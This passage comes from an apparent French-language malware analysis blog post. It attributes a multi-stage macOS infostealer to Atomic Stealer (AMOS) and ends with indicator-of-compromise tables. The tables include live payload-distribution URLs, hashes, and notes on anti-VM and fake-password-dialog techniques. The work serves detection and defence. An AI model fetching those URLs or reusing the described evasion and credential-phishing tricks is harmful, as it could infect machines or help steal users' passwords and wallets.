C'est le design qui fonctionne. L'invité était une machine virtuelle, l'échantillon vérifie `kern.hv_vmm_present`, `hw.model` et le registre IOKit contre une liste contenant `vmware`, `qemu` et `kvm`, et déclencher un contrôle ne l'arrête pas, ça corrompt la clé. Donc il a tourné, déchiffré du bruit, n'en a rien fait, et est retourné de `main`. **Un verdict de sandbox propre sur un échantillon bâti ainsi n'est pas une preuve que le fichier est inoffensif, c'est une preuve que la sandbox a été reconnue.**

Deux choses dans le rapport confirment des trouvailles de l'analyse statique. Il n'y a aucun `osascript` nulle part dans l'arbre des processus, exactement comme le prédit la route via le composant OSA, puisque le script tourne en process et ne devient jamais un enfant. Et l'échantillon n'apparaît pas du tout dans la liste des processus, ce qui colle à quelque chose qui vit quelques centaines de millisecondes.

Les deux rapports listent aussi des adresses IP contactées. Je ne les publie pas comme indicateurs. La plupart sont de l'infrastructure Apple et Amazon ou le résolveur DNS de l'invité, aucune n'est signalée par un quelconque moteur, et ce binaire n'a aucune API socket dans ses imports et ne résout rien de lié au réseau via `dlsym`. C'est du trafic d'arrière-plan de l'invité. La seule exception que je garderais à l'œil est `185.196.12.16`, en Roumanie, qui est la seule adresse qui apparaît dans les deux rapports et n'appartient ni à Apple ni à Amazon. Ça reste pas une preuve, puisque les deux rapports peuvent venir de la même détonation.

---

# Identifier le payload - Atomic Stealer (AMOS)

Tout ce qui précède cette ligne a été écrit avant que j'aie une réponse à la question sur laquelle l'article se termine. Depuis, j'ai repassé la littérature publique sur les infostealers macOS, et je suis assez confiant pour mettre un nom sur la famille : il s'agit d'**Atomic macOS Stealer**, mieux connu sous le nom d'**AMOS**.

Je veux être précis sur le genre de confiance que c'est. Rien de ce qui suit ne vient de l'échantillon lui-même. Je n'ai pas eu de second build non chiffré, et je n'ai pas capturé d'échange C2 live. Ce qui suit est une correspondance au niveau de la famille : chaque choix de design distinctif récupéré au stage 3 a un pendant AMOS documenté, et pris ensemble ils sont trop spécifiques pour être une coïncidence. C'est de l'attribution par empreinte, pas par déchiffrement.

AMOS est vendu en malware-as-a-service depuis avril 2023, distribué via Telegram et des forums de hackers autour de 3 000 $ par mois ([SentinelOne](https://www.sentinelone.com/blog/atomic-stealer-threat-actor-spawns-second-variant-of-macos-malware-sold-on-telegram/)), et en 2025 il était devenu la plus grande famille de malware macOS en volume : la télémétrie de Sophos le place à environ 40% de toutes les mises à jour de protection macOS cette année-là, et près de la moitié de tous les signalements clients liés aux stealers depuis ([Sophos](https://www.sophos.com/en-us/blog/why-amos-matters-the-macos-malware-stealing-data-at-scale)). Chaque détail opérationnel que cet article a récupéré de façon indépendante s'aligne avec le fonctionnement documenté d'AMOS :

- **L'appât.** Un faux installeur cracké plus un collage Terminal ClickFix n'est pas un pattern générique ici, c'est la méthode de livraison signature d'AMOS. Trend Micro a documenté une campagne AMOS dédiée bâtie autour exactement de ce prétexte, des applis macOS crackées utilisées comme hameçon ([Trend Micro](https://www.trendmicro.com/en_us/research/25/i/an-mdr-analysis-of-the-amos-stealer-campaign.html)).
- **L'empreinte anti-VM.** Les contrôles `hw.model`, `machdep.cpu.brand_string` et registre IOKit récupérés de la table de constantes du stage 3, cherchant `qemu`, `vmware` et `kvm`, sont les mêmes champs et les mêmes cibles documentés pour l'évasion de sandbox d'AMOS ([Sophos](https://www.sophos.com/en-us/blog/why-amos-matters-the-macos-malware-stealing-data-at-scale)).
- **Le cœur AppleScript.** La logique de vol d'AMOS est bâtie autour d'AppleScript plutôt que d'une routine Mach-O native, y compris une astuce bien connue où il usurpe l'invite de mot de passe macOS avec un appel `display dialog` et un champ réponse masqué, puis remet le mot de passe capturé au processus du stealer ([Picus Security](https://www.picussecurity.com/resource/blog/atomic-stealer-amos-macos-threat-analysis)). C'est une réponse plausible, et franchement plus intéressante, à ce que l'AppleScript de 194 octets encore vide dans cet échantillon était censé devenir.
- **Le payload verrouillé par le C2.** Sophos décrit des clients AMOS s'enregistrant auprès du C2 via un endpoint de style `/api/join/` et ne tirant qu'ensuite d'autres tâches. C'est précisément la forme de la lacune que cet article n'a pas pu combler : un bloc de 79 Ko, indépendamment keyé, que le binaire ne peut pas déchiffrer seul. Si la clé de ce bloc n'existe que sur le serveur de l'opérateur et n'est remise qu'après le check-in, ça expliquerait pourquoi balayer le fichier à la recherche de structure n'a rien donné.
- **Le tracking de build par affilié.** Les en-têtes `user` et `BuildID` du stage 2 se lisent naturellement comme de la comptabilité MaaS une fois qu'on connaît le modèle : AMOS n'est pas l'outil privé d'un seul opérateur, c'est un produit vendu à de nombreux affiliés, et chacun reçoit un build distinct pour suivre son propre trafic.

Si le reste de la chaîne colle à ce point, alors ce que les 79 Ko contiennent le plus probablement, une fois déverrouillés avec une clé que cet échantillon ne porte jamais, c'est la vraie routine de collecte d'AMOS : items du Keychain, mots de passe de navigateur enregistrés, cookies et données d'autofill, extensions de portefeuilles de cryptomonnaies, et fichiers tirés du Bureau, des Documents et des Notes. Je n'ai pas vérifié que ce build précis fait exactement ça. Je suis assez confiant dans la correspondance de famille pour le dire, et assez honnête pour signaler que le fichier devant moi refuse toujours de le prouver.

---

# Conclusion

Quatre stages, et chacun se cache d'une manière différente : une URL enveloppée en base64 pour passer l'humain, un script shell bourré de leurres pour faire perdre du temps à l'analyste, des échappements octaux pour déjouer un grep, et enfin un Mach-O qui retire chaque chaîne, bâtit sa propre crypto et lie la clé de déchiffrement à l'intégrité de son propre code. Aucune de ces astuces n'est exotique prise isolément. Mises ensemble, elles suffisent à sortir d'une sandbox avec un verdict propre.

Le résumé honnête, c'est que la chaîne est cartographiée jusqu'à la dernière porte, et que cette porte porte maintenant un nom. Je sais comment le payload se protège, comment sa clé est construite, pourquoi les données restantes ne sortiront pas du fichier seul, et, avec une confiance raisonnable issue de la correspondance avec la littérature publique plutôt que du déchiffrement de cet échantillon précis, que la famille derrière est Atomic Stealer (AMOS). Ce que je n'ai toujours pas, c'est une preuve issue de ce build précis : le vrai AppleScript, la clé du second stage et la routine d'exfiltration elle-même sont tous restés hors de portée.

Donc si vous bossez sur le malware macOS et que quoi que ce soit là-dedans vous paraît familier, si vous avez un échantillon de la même famille ou un build apparenté, ou si vous repérez simplement quelque chose que j'ai mal compris, j'aimerais sincèrement vous entendre. Les corrections sont aussi bienvenues que du nouveau matériel. Le reverse engineering n'est pas mon domaine, et ce write-up ne fera que gagner à être décortiqué.

---

# Indicateurs de compromission

**Famille de malware :** Atomic macOS Stealer (AMOS), d'après la corrélation de TTP dans [Identifier le payload - Atomic Stealer (AMOS)](#identifier-le-payload---atomic-stealer-amos) ci-dessus. C'est une correspondance au niveau de la famille contre la littérature publique, pas une confirmation par déchiffrement du payload de cet échantillon précis.

## Domaines

Les deux domaines ne sont pas signalés comme malveillants sur les bases CTI publiques.

| Valeur           | Description                       |
| ---------------- | --------------------------------- |
| `haven-10.com`   | Hôte de distribution du payload |
| `haven-vibe.com` | C2 de télémétrie / tracking victime |

## URL

| Valeur                                                                                       | Description                                                                 |
| -------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------- |
| `https://haven-10.com/curl/fafbe689243ef2bc2563a9fab50b15212b077baca2427c3250b9b49c034e0aad` | Point d'entrée stage 0 ; sert le stage 1. Token par victime, probablement à usage unique |
| `https://haven-10.com/2kqYRM0DCrnyJgoS4gVLl_FHJRRdTUhGCbjyuYwpZ6c/kis/update`                | Payload Mach-O du stage 3                                                  |
| `https://haven-vibe.com/api/metrics/run?event=pasted`                                        | Beacon d'infection ; se déclenche avant la récupération du payload        |

## Hashes

| Algorithme | Valeur                                                             | Description                                  |
| ---------- | ------------------------------------------------------------------ | -------------------------------------------- |
| SHA-256    | `b58aca0fc7ac1c12dc5eb4c81d2d2439bb0d147df9899efc60fe9c4138ae15f4` | Loader zsh obfusqué du stage 1             |
| SHA-256    | `281870414e00e8abefafaca2bb3be289e28e4943d10329892fbe55c90f935cb5` | Script zsh désobfusqué du stage 2          |
| SHA-256    | `2546ca39aaf50e6f1e86072ac132928a315b5c3b4f0faffe21d8c93456aeef4e` | Binaire universel Mach-O du stage 3        |
| SHA-1      | `0fa4ccf680210672ce370d82af503a74d68097ef`                         | Binaire universel Mach-O du stage 3        |
| MD5        | `dde816624bd9b3da4d4cc0d7974e03af`                                 | Binaire universel Mach-O du stage 3        |
| SSDEEP     | `3072:CUBIgpuIIP2nAiVwhzOq9exGDuFbSauEXw2nCiV4hzOqtexODuFb:/agYZPuAQwhzOq9ENQuCQ4hzOqtU` | Fuzzy hash du stage 3, utile pour trouver des variantes reconstruites |
| SHA-256    | `dc62ca701401c295833215828c557dae15e7d2610a3ee4c107aaeaa97e57d71e` | Stage 3, slice arm64 uniquement              |
| SHA-256    | `d9deda9e16f1f0e78819da6c8e840fa057de884d6e6314da6a334132673e2794` | Stage 3, slice x86_64 uniquement             |

Le binaire du stage 3 est [disponible sur VirusTotal](https://www.virustotal.com/gui/file/2546ca39aaf50e6f1e86072ac132928a315b5c3b4f0faffe21d8c93456aeef4e).

## Autres artefacts

| Type               | Valeur                                                       | Description                                                    |
| ------------------ | ------------------------------------------------------------ | -------------------------------------------------------------- |
| En-tête HTTP       | `user: AgIxVpYoHa0x75e70ntJinUYPQEz9sq8CjRlVdwqHL-MFy_PxI0p` | Identifiant par victime                                        |
| En-tête HTTP       | `BuildID: AgIqxBZb-TnKd_Jro0epBynuU0_UawhKjCy0w41XWyII`      | Identifiant de build campagne / affilié                        |
| Chemin de fichier  | `/tmp/helper`                                                | Emplacement de dépôt du stage 3, `chmod +x`, attributs étendus effacés |
| Pattern d'URI      | `/curl/<64-hex>`, `/kis/update`                              | Branchement par préfixe de chemin sur l'hôte de distribution   |
| Identifiant de signature | `setup-2345e5dcbb6d6682548b8830d6c9194095c6b87b`       | Identité de signature de code ad-hoc du stage 3              |
| UUID Mach-O        | `f767520a-ae70-3058-a02b-81087307c896`                       | Stage 3, slice arm64                                           |
| UUID Mach-O        | `e014fdb5-0db3-3052-8f68-2f6a1eb632bf`                       | Stage 3, slice x86_64                                          |
| Constante embarquée | `ccf64bd8006497c59ed49c7da3a581d1d7a8ad880d684dcdd59b5944e33be031` | `SHA-256(__TEXT.__text)` attendu stocké à `0x10000c070`, slice arm64. Épingle ce build précis, puisque toute recompilation le change |
| Sel crypto         | `a967a8dc507282aaa53e8498c3b6606cb4308ff0efdb74cd7e1a42f99cb4e539` | Sel PBKDF2, stocké à `0x10000c0b0`, slice arm64               |

## Machines d'analyse blacklistées par l'échantillon

Ce ne sont pas des indicateurs de compromission. Ce sont les identifiants matériels sur lesquels le stage 3 refuse de tourner, codés en dur par l'opérateur après que ces machines ont servi à analyser un build antérieur. Si l'une d'elles est la vôtre, considérez-la comme grillée.

| Type            | Valeur                                 |
| --------------- | -------------------------------------- |
| Série machine   | `zf4dtjrdmf`                           |
| Série machine   | `z31fhxyq0j`                           |
| Série machine   | `c07t508tg1j2`                         |
| Série machine   | `c02tm2zbhx87`                         |
| UUID matériel   | `16419285-2711-56f7-a9ed-f41e752e1009` |

---

La liste complète des IOC est disponible au format STIX 2.1 : [`ioc/analyzing-amos-stealer-campaign.stix.json`](/files/ioc/analyzing-amos-stealer-campaign.stix.json.html) ([raw](/raw/ioc/analyzing-amos-stealer-campaign.stix.json)).
